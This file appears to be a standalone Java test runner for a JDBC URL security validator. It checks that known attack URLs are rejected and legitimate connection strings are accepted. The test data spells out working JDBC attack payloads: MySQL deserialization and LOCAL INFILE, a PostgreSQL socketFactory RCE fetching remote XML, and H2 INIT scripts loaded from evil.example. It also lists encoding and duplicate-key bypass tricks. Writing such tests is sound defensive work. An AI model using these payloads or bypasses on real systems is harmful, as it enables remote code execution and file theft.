package com.platform.security.jdbc;

import java.util.ArrayList;
import java.util.List;
import java.util.Properties;

/**
 * Self-contained test runner (no JUnit dependency): javac + java is all
 * it needs. Exits non-zero if any case fails.
 */
public final class ValidatorTestMain {

    private static int passed = 0;
    private static final List<String> failures = new ArrayList<>();

    public static void main(String[] args) {
        attackCases();
        bypassCases();
        legitimateCases();
        propertiesObjectCases();
        strictModeCases();
        structuralCases();

        System.out.println();
        System.out.println("passed: " + passed + ", failed: " + failures.size());
        for (String f : failures) {
            System.out.println("FAIL: " + f);
        }
        System.exit(failures.isEmpty() ? 0 : 1);
    }

    /* ---------------- known attack payloads ---------------- */

    static void attackCases() {
        // MySQL fake-server deserialization chain (the classic payload)
        blocked("jdbc:mysql://evil.example:3306/test?autoDeserialize=true"
                + "&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor");
        blocked("jdbc:mysql://evil.example:3306/test?autoDeserialize=true"
                + "&statementInterceptors=com.evil.Payload");
        // LOCAL INFILE file read
        blocked("jdbc:mysql://evil.example/test?allowLoadLocalInfile=true");
        blocked("jdbc:mysql://evil.example/test?allowUrlInLocalInfile=true");
        // statement execution at connect time
        blocked("jdbc:mysql://evil.example/test?initStmt=SELECT 1");
        blocked("jdbc:mysql://evil.example/test?allowMultiQueries=true");
        // class-loading hooks
        blocked("jdbc:mysql://evil.example/test?socketFactory=com.evil.Factory");
        blocked("jdbc:mysql://evil.example/test?authenticationPlugins=com.evil.Plugin");
        blocked("jdbc:mysql://evil.example/test?connectionLifecycleInterceptors=com.evil.X");
        blocked("jdbc:mysql://evil.example/test?logger=com.evil.Logger");

        // PostgreSQL socketFactory RCE (Spring XML context instantiation)
        blocked("jdbc:postgresql://evil.example:5432/test"
                + "?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext"
                + "&socketFactoryArg=http://evil.example/payload.xml");
        // PostgreSQL arbitrary file write
        blocked("jdbc:postgresql://evil.example/test?loggerFile=/tmp/pwned&loggerLevel=1");
        blocked("jdbc:postgresql://evil.example/test?sslfactory=com.evil.Factory");
        blocked("jdbc:postgresql://evil.example/test?authenticationPluginClassName=com.evil.X");

        // H2 INIT script execution / RCE
        blocked("jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'http://evil.example/x.sql'");
        blocked("jdbc:h2:mem:test;INIT=CREATE ALIAS EXEC AS 'String s(String c){return c;}'");
        blocked("jdbc:h2:tcp://evil.example:9092/mem:test;INIT=RUNSCRIPT FROM 'http://evil/x.sql'");
        blocked("jdbc:h2:file:/tmp/x;INIT=CREATE ALIAS X FOR 'com.evil.Payload'");
    }

    /* ---------------- parser-differential bypass attempts ---------------- */

    static void bypassCases() {
        // case variation (H2 keys are case-insensitive; we fold everywhere)
        blocked("jdbc:h2:mem:test;init=RUNSCRIPT FROM 'http://evil/x.sql'");
        blocked("jdbc:h2:mem:test;InIt=RUNSCRIPT FROM 'http://evil/x.sql'");
        blocked("jdbc:mysql://evil/test?AutoDeserialize=true");
        blocked("jdbc:mysql://evil/test?AUTODESERIALIZE=true");
        blocked("jdbc:postgresql://evil/test?SocketFactory=com.evil.X");

        // percent-encoded key (pgjdbc URL-decodes parameter names)
        blocked("jdbc:postgresql://evil/test?%73ocketFactory=com.evil.X");
        blocked("jdbc:postgresql://evil/test?socket%46actory=com.evil.X");
        blocked("jdbc:mysql://evil/test?%61utoDeserialize=true");
        blocked("jdbc:mysql://evil/test?auto%44eserialize=true");

        // duplicate key, dangerous value second (last-wins drivers)
        blocked("jdbc:mysql://evil/test?autoDeserialize=false&autoDeserialize=true");
        // duplicate key, dangerous value first (first-wins drivers)
        blocked("jdbc:mysql://evil/test?autoDeserialize=true&autoDeserialize=false");
        // same canonical key via encoding — duplicate detection must see it
        blocked("jdbc:postgresql://evil/test?socketFactory=x&%73ocketFactory=y");

        // MySQL address=() host syntax smuggling properties into the authority
        blocked("jdbc:mysql://address=(host=evil)(port=3306)(autoDeserialize=true)/db");
        blocked("jdbc:mysql://address=(host=evil)(port=3306)/db?useSSL=false");

        // userinfo / weird authority
        blocked("jdbc:mysql://user:pass@evil:3306/db");
        blocked("jdbc:mysql://evil:3306,/db");

        // whitespace-padded H2 key
        blocked("jdbc:h2:mem:test; INIT =RUNSCRIPT FROM 'http://evil/x.sql'");

        // control characters
        blocked("jdbc:mysql://evil/test?autoDeserialize%0a=true");
        blocked("jdbc:mysql://evil/test?x=1\n&autoDeserialize=true");

        // unsupported / smuggled schemes
        blocked("jdbc:sqlite:/tmp/x.db");
        blocked("jdbc:mysqlx://evil/test");
        blocked("jdbc:h2v2:mem:test;INIT=x");
        blocked("not-a-jdbc-url");
        blocked("");

        // malformed property lists a lenient driver might recover from
        blocked("jdbc:mysql://evil/test?a=1&&autoDeserialize=true");
        blocked("jdbc:mysql://evil/test?=autoDeserialize");
        blocked("jdbc:h2:mem:test;;INIT=x");

        // Properties-object channel: dangerous key passed beside a clean URL
        Properties p = new Properties();
        p.setProperty("socketFactory", "com.evil.Factory");
        blocked("jdbc:postgresql://db.internal:5432/app", p);

        Properties p2 = new Properties();
        p2.setProperty("INIT", "RUNSCRIPT FROM 'http://evil/x.sql'");
        blocked("jdbc:h2:mem:report", p2);

        Properties p3 = new Properties();
        p3.setProperty("autoDeserialize", "true");
        blocked("jdbc:mysql://db.internal:3306/app?useSSL=true", p3);
    }

    /* ---------------- legitimate URLs that must keep working ---------------- */

    static void legitimateCases() {
        // MySQL: timeouts, charset, TLS/certs, timezone
        allowed("jdbc:mysql://db.internal:3306/reporting?useUnicode=true"
                + "&characterEncoding=UTF-8&connectionCollation=utf8mb4_unicode_ci"
                + "&serverTimezone=Asia/Shanghai"
                + "&connectTimeout=5000&socketTimeout=60000"
                + "&useSSL=true&requireSSL=true&verifyServerCertificate=true"
                + "&trustCertificateKeyStoreUrl=file:/etc/pki/truststore.jks"
                + "&trustCertificateKeyStorePassword=changeit");
        allowed("jdbc:mysql://db.internal/reporting");
        allowed("jdbc:mysql://db1:3306,db2:3306/reporting?connectTimeout=3000");
        allowed("jdbc:mysql:loadbalance://db1,db2/reporting?useSSL=false");
        allowed("jdbc:mysql://[::1]:3306/reporting?characterEncoding=utf8");
        allowed("jdbc:mysql+srv://db.internal/reporting?useSSL=true");

        // PostgreSQL: timeouts, SSL certs, app name, schema
        allowed("jdbc:postgresql://db.internal:5432/reporting?connectTimeout=5"
                + "&socketTimeout=60&ssl=true&sslmode=verify-full"
                + "&sslrootcert=/etc/pki/ca.crt&sslcert=/etc/pki/client.crt"
                + "&sslkey=/etc/pki/client.pk8"
                + "&ApplicationName=bi-platform&currentSchema=analytics");
        allowed("jdbc:postgresql://db.internal/reporting");
        allowed("jdbc:postgresql://db1:5432,db2:5432/reporting?targetServerType=primary");
        allowed("jdbc:postgresql:reporting?connectTimeout=5");
        allowed("jdbc:postgresql:///reporting?sslmode=prefer");

        // H2: in-memory and tcp, benign settings
        allowed("jdbc:h2:mem:reporting;DB_CLOSE_DELAY=-1;MODE=MySQL");
        allowed("jdbc:h2:tcp://db.internal:9092/mem:reporting;LOCK_TIMEOUT=10000");
        allowed("jdbc:h2:file:/var/lib/platform/cache;AUTO_SERVER=TRUE");
        allowed("jdbc:h2:~/reporting;CACHE_SIZE=65536");
        allowed("jdbc:h2:mem:reporting");
    }

    /* ---------------- Properties object channel ---------------- */

    static void propertiesObjectCases() {
        Properties ok = new Properties();
        ok.setProperty("connectTimeout", "5000");
        ok.setProperty("characterEncoding", "UTF-8");
        allowed("jdbc:mysql://db.internal:3306/app", ok);

        Properties okPg = new Properties();
        okPg.setProperty("sslmode", "verify-full");
        okPg.setProperty("sslrootcert", "/etc/pki/ca.crt");
        okPg.setProperty("ApplicationName", "bi-platform");
        allowed("jdbc:postgresql://db.internal:5432/app", okPg);

        // non-string entries must be rejected
        Properties weird = new Properties();
        weird.put(new Object(), "x");
        blocked("jdbc:mysql://db.internal/app", weird);
    }

    /* ---------------- strict allow-list mode ---------------- */

    static void strictModeCases() {
        ValidationPolicy strict = ValidationPolicy.builder()
                .mode(ValidationPolicy.Mode.STRICT_ALLOWLIST)
                .build();

        // known-benign still passes
        try {
            JdbcUrlValidator.validate(
                    "jdbc:mysql://db.internal:3306/app?connectTimeout=5000"
                            + "&characterEncoding=UTF-8&useSSL=true", null, strict);
            pass();
        } catch (JdbcUrlSecurityException e) {
            fail("strict mode blocked benign MySQL URL: " + e.getMessage());
        }

        // unknown property rejected in strict mode even though not dangerous
        try {
            JdbcUrlValidator.validate(
                    "jdbc:mysql://db.internal:3306/app?profileSQL=true", null, strict);
            fail("strict mode allowed unlisted property profileSQL");
        } catch (JdbcUrlSecurityException e) {
            pass();
        }

        // dangerous still rejected
        try {
            JdbcUrlValidator.validate(
                    "jdbc:postgresql://db/app?socketFactory=com.evil.X", null, strict);
            fail("strict mode allowed socketFactory");
        } catch (JdbcUrlSecurityException e) {
            pass();
        }

        // custom extension: platform-specific extra deny
        ValidationPolicy custom = ValidationPolicy.builder()
                .deny("sessionVariables")
                .build();
        try {
            JdbcUrlValidator.validate(
                    "jdbc:mysql://db.internal/app?sessionVariables=sql_mode=''", null, custom);
            fail("custom deny of sessionVariables not enforced");
        } catch (JdbcUrlSecurityException e) {
            pass();
        }
    }

    /* ---------------- structural edge cases ---------------- */

    static void structuralCases() {
        // null URL
        try {
            JdbcUrlValidator.validate(null);
            fail("null URL accepted");
        } catch (JdbcUrlSecurityException e) {
            pass();
        }

        // over-length URL
        StringBuilder longUrl = new StringBuilder("jdbc:mysql://db.internal/app?x=");
        while (longUrl.length() < 5000) {
            longUrl.append('a');
        }
        try {
            JdbcUrlValidator.validate(longUrl.toString());
            fail("over-length URL accepted");
        } catch (JdbcUrlSecurityException e) {
            pass();
        }

        // bad ports
        blocked("jdbc:mysql://db.internal:0/app");
        blocked("jdbc:mysql://db.internal:99999/app");
        blocked("jdbc:mysql://db.internal:abc/app");
        blocked("jdbc:postgresql://db.internal:/app");

        // parsed structure is exposed correctly
        try {
            ParsedJdbcUrl parsed = JdbcUrlValidator.validate(
                    "jdbc:mysql://db1:3306,db2:3307/reporting?connectTimeout=5000");
            if (parsed.driverType() != DriverType.MYSQL
                    || parsed.hosts().size() != 2
                    || !"reporting".equals(parsed.database())
                    || parsed.properties().size() != 1) {
                fail("parsed structure mismatch: " + parsed.hosts());
            } else {
                pass();
            }
        } catch (JdbcUrlSecurityException e) {
            fail("valid multi-host URL rejected: " + e.getMessage());
        }
    }

    /* ---------------- helpers ---------------- */

    private static void blocked(String url) {
        blocked(url, null);
    }

    private static void blocked(String url, Properties props) {
        try {
            JdbcUrlValidator.validate(url, props);
            fail("should have been BLOCKED but was allowed: " + sanitize(url));
        } catch (JdbcUrlSecurityException e) {
            pass();
        }
    }

    private static void allowed(String url) {
        allowed(url, null);
    }

    private static void allowed(String url, Properties props) {
        try {
            JdbcUrlValidator.validate(url, props);
            pass();
        } catch (JdbcUrlSecurityException e) {
            fail("should have been ALLOWED but was blocked (" + e.getMessage()
                    + "): " + sanitize(url));
        }
    }

    private static void pass() {
        passed++;
    }

    private static void fail(String msg) {
        failures.add(msg);
    }

    private static String sanitize(String url) {
        return url.length() > 120 ? url.substring(0, 120) + "..." : url;
    }
}
